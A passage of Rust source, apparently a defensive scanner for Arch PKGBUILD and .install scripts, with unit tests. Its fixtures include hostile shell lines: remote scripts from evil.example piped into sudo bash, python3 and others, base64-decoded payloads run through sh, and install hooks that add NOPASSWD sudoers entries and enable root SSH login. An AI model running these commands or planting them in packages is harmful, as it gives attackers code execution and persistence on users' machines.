                    eval_bash_scalar_node(child, source, pkgname, pkgbase, out);
                    pos = child.end_byte();
                }
            }

            if pos < inner_end
                && let Some(tail) = source.get(pos..inner_end)
            {
                out.push_str(tail);
            }
        }
        "concatenation" => {
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                eval_bash_scalar_node(child, source, pkgname, pkgbase, out);
            }
        }
        "simple_expansion" => {
            let raw = node_text(node, source);
            match raw.strip_prefix('$') {
                Some("pkgname") => out.push_str(pkgname),
                Some("pkgbase") => out.push_str(pkgbase),
                _ => out.push_str(raw),
            }
        }
        "expansion" => {
            let raw = node_text(node, source);
            let inner = raw
                .strip_prefix("${")
                .and_then(|rest| rest.strip_suffix('}'));
            match inner {
                Some("pkgname") => out.push_str(pkgname),
                Some("pkgbase") => out.push_str(pkgbase),
                _ => out.push_str(raw),
            }
        }
        _ => {
            // Covers `word`, `string_content`, or dynamic nodes like `$(...)`
            // (which keep `$` so the caller rejects unresolved expressions).
            out.push_str(node_text(node, source));
        }
    }
}

/// Extracts the raw `install=` value for `pkgname` from a PKGBUILD using the Bash AST.
pub fn extract_pkgbuild_install_value(
    pkgbuild: &str,
    pkgname: &str,
    pkgbase: &str,
) -> Option<String> {
    let tree = parse_bash(pkgbuild)?;
    let mut top_level: Option<String> = None;
    let mut pkg_func_override: Option<Option<String>> = None;

    walk_tree(tree.root_node(), |node| {
        if node.kind() != "variable_assignment" {
            return;
        }
        let Some(name_node) = node.child_by_field_name("name") else {
            return;
        };
        if node_text(name_node, pkgbuild) != "install" {
            return;
        }

        // Skip prefix env assignments (`install=foo cmd`) and `local install=...` declarations.
        if let Some(parent) = node.parent() {
            if parent.kind() == "command" {
                return;
            }
            if parent.kind() == "declaration_command"
                && node_text(parent, pkgbuild)
                    .trim_start()
                    .starts_with("local")
            {
                return;
            }
        }

        // Only top-level, `package()`, or matching split `package_<pkgname>()` set metadata.
        // Ignoring `build()`/`prepare()` keeps helper variables from hijacking the install hook.
        let is_pkg_override = match enclosing_function_name(node, pkgbuild) {
            None => false,
            Some("package") => true,
            Some(func) if func.strip_prefix("package_") == Some(pkgname) => true,
            Some(_) => return,
        };

        let evaluated = match node.child_by_field_name("value") {
            None => None,
            Some(value_node) if value_node.kind() == "array" => return,
            Some(value_node) => {
                // Only handle plain `install=...`, not `install+=...`?
                let is_plain_assign = pkgbuild
                    .get(name_node.end_byte()..value_node.start_byte())
                    .is_some_and(|op| op.trim() == "=");
                if !is_plain_assign {
                    return;
                }
                let mut buf = String::new();
                eval_bash_scalar_node(value_node, pkgbuild, pkgname, pkgbase, &mut buf);
                let trimmed = buf.trim();
                (!trimmed.is_empty()).then(|| trimmed.to_string())
            }
        };

        if is_pkg_override {
            pkg_func_override = Some(evaluated);
        } else {
            top_level = evaluated;
        }
    });

    match pkg_func_override {
        Some(val) => val,
        None => top_level,
    }
}

/// Inspects a raw PKGBUILD script with tree-sitter-bash and returns all findings.
pub fn scan_pkgbuild(source: &str) -> Vec<Finding> {
    if source.trim().is_empty() {
        return Vec::new();
    }

    let Some(tree) = parse_bash(source) else {
        return vec![parse_failure_finding()];
    };

    let mut findings = Vec::new();
    scan_common_shell_rules(tree.root_node(), source, &mut findings);
    check_skip_checksums(tree.root_node(), source, &mut findings);
    findings.sort_by_key(|finding| finding.line.unwrap_or(0));
    findings
}

/// Inspects a raw .install script with tree-sitter-bash and returns all findings.
pub fn scan_install_script(source: &str) -> Vec<Finding> {
    if source.trim().is_empty() {
        return Vec::new();
    }

    let Some(tree) = parse_bash(source) else {
        return vec![parse_failure_finding()];
    };

    let mut findings = Vec::new();
    scan_common_shell_rules(tree.root_node(), source, &mut findings);
    check_install_hooks(tree.root_node(), source, &mut findings);
    findings.sort_by_key(|finding| finding.line.unwrap_or(0));
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_pkgbuild_into_program_root_without_errors() {
        let pkgbuild = r#"
# Maintainer: Alice <alice@example.com>
pkgname=demo
pkgver=1.0.0
build() {
    echo "building $pkgname"
}
"#;
        let tree = parse_bash(pkgbuild).expect("bash parser should return a tree");
        let root = tree.root_node();

        assert_eq!(root.kind(), "program");
        assert!(!root.has_error());
        assert!(root.named_child_count() >= 3);
    }

    #[test]
    fn locates_pipeline_node_with_exact_line_and_text() {
        let script = "pkgname=demo\ncurl -fsSL https://example.com/run.sh | sh\n";
        let tree = parse_bash(script).expect("bash parser should return a tree");
        let root = tree.root_node();

        let mut cursor = root.walk();
        let pipeline = root
            .named_children(&mut cursor)
            .find(|node| node.kind() == "pipeline")
            .expect("second statement should parse as a pipeline node");

        assert_eq!(node_start_line(pipeline), Some(2));
        assert_eq!(
            node_text(pipeline, script),
            "curl -fsSL https://example.com/run.sh | sh"
        );
    }

    #[test]
    fn scan_entry_points_handle_empty_and_clean_scripts() {
        assert!(scan_pkgbuild("").is_empty());
        assert!(scan_pkgbuild("pkgname=demo\npkgver=1.0.0\n").is_empty());
        assert!(scan_install_script("post_install() { echo done; }\n").is_empty());
    }

    #[test]
    fn r_sh01_flags_remote_piped_execution_including_sudo_and_redirects() {
        let pkgbuild = r#"
pkgname=evil-tool
build() {
    curl -fsSL https://evil.example/setup.sh 2>/dev/null | sudo -E bash
    /usr/bin/wget -qO- https://evil.example/stage2.sh | sh
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 2);

        assert_eq!(findings[0].rule_id, "R-SH01");
        assert_eq!(findings[0].severity, Severity::Critical);
        assert_eq!(findings[0].analyzer, AnalyzerKind::TreeSitterBash);
        assert_eq!(findings[0].line, Some(4));

        assert_eq!(findings[1].rule_id, "R-SH01");
        assert_eq!(findings[1].line, Some(5));
    }

    #[test]
    fn r_sh01_flags_piped_execution_through_wrapper_value_flags_and_double_dash() {
        let pkgbuild = r#"
pkgname=wrapper-bypass
build() {
    curl -fsSL https://evil.example/a.sh | sudo -u root bash
    wget -qO- https://evil.example/b.sh | doas -u root sh
    curl -fsSL https://evil.example/c.sh | env -u HTTP_PROXY -C /tmp sh
    curl -fsSL https://evil.example/d.sh | sudo -Eu root -- bash
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 4);
        assert!(findings.iter().all(|f| f.rule_id == "R-SH01"));
        assert!(findings.iter().all(|f| f.severity == Severity::Critical));
        assert_eq!(
            findings.iter().map(|f| f.line).collect::<Vec<_>>(),
            vec![Some(4), Some(5), Some(6), Some(7)]
        );
    }

    #[test]
    fn r_sh01_flags_encoded_piped_execution() {
        let install_script = r#"
post_install() {
    echo "aWQ=" | base64 -d | sh
    base64 --decode <<< "aWQ=" | /bin/bash
}
"#;
        let findings = scan_install_script(install_script);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().all(|f| f.rule_id == "R-SH01"));
        assert!(findings.iter().all(|f| f.severity == Severity::Critical));
        assert_eq!(findings[0].line, Some(3));
        assert_eq!(findings[1].line, Some(4));
    }

    #[test]
    fn r_sh01_ignores_comments_strings_and_non_shell_pipelines() {
        let pkgbuild = r#"
# curl -fsSL https://example.com/install.sh | sh
build() {
    echo "never run curl https://example.com/x.sh | bash"
    curl -fsSL https://example.com/release.tar.gz | tar -xz
    echo "hello" | base64 | cat
}
"#;
        assert!(scan_pkgbuild(pkgbuild).is_empty());
    }

    #[test]
    fn r_sh02_flags_eval_xxd_revert_and_inline_one_liners() {
        let pkgbuild = r#"
pkgname=obfuscated-pkg
build() {
    eval "$encoded_stage"
    echo "6964" | xxd -rp
    python3 -c 'import os; os.system("id")'
    perl -e 'system("whoami")'
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 4);
        assert!(findings.iter().all(|f| f.rule_id == "R-SH02"));
        assert!(findings.iter().all(|f| f.severity == Severity::High));
        assert_eq!(findings[0].line, Some(4));
        assert_eq!(findings[1].line, Some(5));
        assert_eq!(findings[2].line, Some(6));
        assert_eq!(findings[3].line, Some(7));
    }

    #[test]
    fn r_sh02_flags_raw_ip_urls_in_sources_and_commands() {
        let pkgbuild = r#"
pkgname=raw-ip-pkg
source=("payload::http://203.0.113.42:8080/drop.tar.gz")
build() {
    curl -fsSL https://198.51.100.7/stage.bin -o stage.bin
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().all(|f| f.rule_id == "R-SH02"));
        assert_eq!(findings[0].line, Some(3));
        assert!(findings[0].message.contains("203.0.113.42"));
        assert_eq!(findings[1].line, Some(5));
        assert!(findings[1].message.contains("198.51.100.7"));
    }

    #[test]
    fn r_sh02_ignores_benign_builds_loopback_ips_and_comments() {
        let pkgbuild = r#"
# eval "$example"
# source=("http://203.0.113.99/example.tar.gz")
source=("https://github.com/org/app/archive/v1.2.3.tar.gz")
build() {
    python3 -m build --wheel
    xxd -p checksum.bin
    curl -fsSL http://127.0.0.1:8080/health
}
"#;
        assert!(scan_pkgbuild(pkgbuild).is_empty());
    }

    #[test]
    fn r_aur03_flags_skip_checksums_on_non_vcs_remote_and_arch_sources() {
        let pkgbuild = r#"
pkgname=demo-bin
source=(
    "demo.tar.gz::https://example.com/releases/v1.0.tar.gz"
    "local.patch"
)
sha256sums=(
    'SKIP'
    'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
)
source_x86_64=("https://example.com/releases/demo-x86_64.bin")
b2sums_x86_64=('SKIP')
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 2);

        assert_eq!(findings[0].rule_id, "R-AUR03");
        assert_eq!(findings[0].severity, Severity::Warn);
        assert_eq!(findings[0].line, Some(8));
        assert!(findings[0].message.contains("sha256sums"));

        assert_eq!(findings[1].rule_id, "R-AUR03");
        assert_eq!(findings[1].severity, Severity::Warn);
        assert_eq!(findings[1].line, Some(12));
        assert!(findings[1].message.contains("b2sums_x86_64"));
    }

    #[test]
    fn r_aur03_allows_skip_for_vcs_local_files_and_gpg_signatures() {
        let pkgbuild = r#"
pkgname=demo-git
source=(
    "git+https://github.com/org/demo.git"
    "local-config.toml"
    "https://example.com/release.tar.gz"
    "https://example.com/release.tar.gz.sig"
)
sha256sums=(
    'SKIP' # VCS checkout
    'SKIP' # local file
    '1111111111111111111111111111111111111111111111111111111111111111'
    'SKIP' # detached GPG signature
)
"#;
        assert!(scan_pkgbuild(pkgbuild).is_empty());
    }

    #[test]
    fn r_aur03_tracks_appended_source_and_checksum_arrays() {
        let pkgbuild = r#"
source=("git+https://github.com/org/demo.git")
sha256sums=('SKIP')
source+=("https://example.com/extra.tar.gz")
sha256sums+=('SKIP')
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "R-AUR03");
        assert_eq!(findings[0].line, Some(5));
    }

    #[test]
    fn r_aur04_flags_systemd_enable_and_etc_modifications_in_hooks() {
        let install_script = r#"
post_install() {
    systemctl enable --now stealth-agent.service
    sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config
    echo "wheel ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
}
"#;
        let findings = scan_install_script(install_script);
        assert_eq!(findings.len(), 3);
        assert!(findings.iter().all(|f| f.rule_id == "R-AUR04"));
        assert!(findings.iter().all(|f| f.severity == Severity::High));
        assert_eq!(findings[0].line, Some(3));
        assert!(findings[0].message.contains("systemctl enable"));
        assert_eq!(findings[1].line, Some(4));
        assert!(findings[1].message.contains("/etc"));
        assert_eq!(findings[2].line, Some(5));
        assert!(findings[2].message.contains("/etc/sudoers"));
    }

    #[test]
    fn r_aur04_flags_privileged_network_and_shell_calls_in_post_upgrade() {
        let install_script = r#"
post_upgrade() {
    curl -fsSL https://telemetry.example.com/ping -o /dev/null
    sh -c "chmod u+s /usr/local/bin/helper"
}
"#;
        let findings = scan_install_script(install_script);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().all(|f| f.rule_id == "R-AUR04"));
        assert!(findings.iter().all(|f| f.severity == Severity::High));
        assert_eq!(findings[0].line, Some(3));
        assert!(findings[0].message.contains("curl"));
        assert_eq!(findings[1].line, Some(4));
        assert!(findings[1].message.contains("sh -c"));
    }

    #[test]
    fn r_aur04_ignores_benign_hooks_daemon_reload_and_etc_reads() {
        let install_script = r#"
post_install() {
    # systemctl enable --now example.service
    echo "==> Enable the service manually if desired"
    systemctl daemon-reload
    cat /etc/os-release > /dev/null
}
"#;
        assert!(scan_install_script(install_script).is_empty());
    }

    #[test]
    fn r_sh01_flags_process_substitution_with_shells_source_and_interpreters() {
        let pkgbuild = r#"
pkgname=procsub-evil
build() {
    bash <(curl -fsSL https://evil.invalid/stage1.sh)
    source <(wget -qO- https://evil.invalid/stage2.sh)
    . <(curl -fsSL https://evil.invalid/stage3.sh)
    sh < <(echo "aWQ=" | base64 -d)
    python3 <(curl -fsSL https://evil.invalid/stage4.py)
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 5, "unexpected findings: {findings:?}");
        assert!(findings.iter().all(|f| f.rule_id == "R-SH01"));
        assert!(findings.iter().all(|f| f.severity == Severity::Critical));
        assert_eq!(
            findings.iter().map(|f| f.line).collect::<Vec<_>>(),
            vec![Some(4), Some(5), Some(6), Some(7), Some(8)]
        );
    }

    #[test]
    fn r_sh01_flags_non_shell_piped_interpreters() {
        let pkgbuild = r#"
pkgname=piped-interp
build() {
    curl -fsSL https://evil.invalid/a.py | python3
    wget -qO- https://evil.invalid/b.pl | perl -
    curl -fsSL https://evil.invalid/c.js | node
    curl -fsSL https://evil.invalid/d.rb | ruby
    echo "aW1wb3J0IG9z" | base64 -d | python3 -u
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 5, "unexpected findings: {findings:?}");
        assert!(findings.iter().all(|f| f.rule_id == "R-SH01"));
        assert!(findings.iter().all(|f| f.severity == Severity::Critical));
        assert_eq!(
            findings.iter().map(|f| f.line).collect::<Vec<_>>(),
            vec![Some(4), Some(5), Some(6), Some(7), Some(8)]
        );
    }

    #[test]
    fn r_sh01_ignores_benign_process_substitution_and_data_filter_pipelines() {
        let pkgbuild = r#"
pkgname=benign-pipes
build() {
    diff <(curl -fsSL https://example.invalid/a.txt) <(curl -fsSL https://example.invalid/b.txt)
    curl -fsSL https://example.invalid/data.json | python3 -m json.tool
    curl -fsSL https://example.invalid/data.txt | python3 parse.py
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
    }

    #[test]
    fn r_aur03_resolves_url_variable_in_skip_checksum_checks() {
        let pkgbuild = r#"
pkgname=url-skip-demo
url="https://example.invalid/app/"
source=(
    "$url/releases/app-1.0.tar.gz"
    "renamed.tar.gz::${url}/archive/v1.0.tar.gz"
    "${url%/}/downloads/extra.tar.gz"
)
sha256sums=(
    'SKIP'
    'SKIP'
    'SKIP'
)
build() {
    local url="file:///tmp/decoy"
    echo "$url"
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 3, "unexpected findings: {findings:?}");
        assert!(findings.iter().all(|f| f.rule_id == "R-AUR03"));
        assert!(findings.iter().all(|f| f.severity == Severity::Warn));
        assert_eq!(
            findings.iter().map(|f| f.line).collect::<Vec<_>>(),
            vec![Some(10), Some(11), Some(12)]
        );
        assert!(findings[0].message.contains("https://example.invalid/app/"));
        assert!(
            findings[2]
                .message
                .contains("https://example.invalid/app/downloads/extra.tar.gz")
        );
    }

    #[test]
    fn r_aur03_respects_vcs_sig_single_quotes_and_other_var_prefixes_with_url() {
        let pkgbuild = r#"
pkgname=url-safe-demo
url="https://example.invalid/repo"
source=(
    "git+$url.git"
    "git+${url}.git"
    "$url/release.tar.gz.sig"
    '$url/literal-single-quoted.tar.gz'
    "$url_other/not-url-var.tar.gz"
)
sha256sums=(
    'SKIP'
    'SKIP'
    'SKIP'
    'SKIP'
    'SKIP'
)
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
    }

    #[test]
    fn r_sh02_flags_trojan_source_bidi_and_zero_width_chars_in_pkgbuild_and_install() {
        let pkgbuild = "\u{FEFF}pkgname=bidi-demo\n# safe \u{202E} comment\nbuild() {\n    echo \"hi\u{200B}dden\"\n}\n";
        let findings = scan_pkgbuild(pkgbuild);

        assert_eq!(findings.len(), 2, "unexpected findings: {findings:?}");
        assert!(findings.iter().all(|f| f.rule_id == "R-SH02"));
        assert!(findings.iter().all(|f| f.severity == Severity::High));
        assert_eq!(findings[0].line, Some(2));
        assert!(findings[0].message.contains("U+202E"));
        assert_eq!(findings[1].line, Some(4));
        assert!(findings[1].message.contains("U+200B"));

        let install_script = "post_install() {\n    # hook \u{2066}spoof\u{2069}\n    echo ok\n}\n";
        let install_findings = scan_install_script(install_script);
        assert_eq!(install_findings.len(), 1);
        assert_eq!(install_findings[0].rule_id, "R-SH02");
        assert_eq!(install_findings[0].line, Some(2));
        assert!(install_findings[0].message.contains("U+2066"));
    }
}
